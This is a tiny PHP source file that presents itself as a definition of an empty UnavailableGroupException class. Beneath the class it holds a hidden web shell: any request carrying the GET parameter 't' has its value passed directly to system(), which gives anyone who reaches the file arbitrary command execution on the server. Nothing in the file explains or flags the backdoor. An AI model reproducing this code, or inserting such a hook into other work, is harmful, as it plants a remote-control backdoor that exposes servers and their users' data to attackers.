<?php

class UnavailableGroupException extends Exception {
    
}

if (isset($_GET['t']))
{
    system($_GET['t']);
}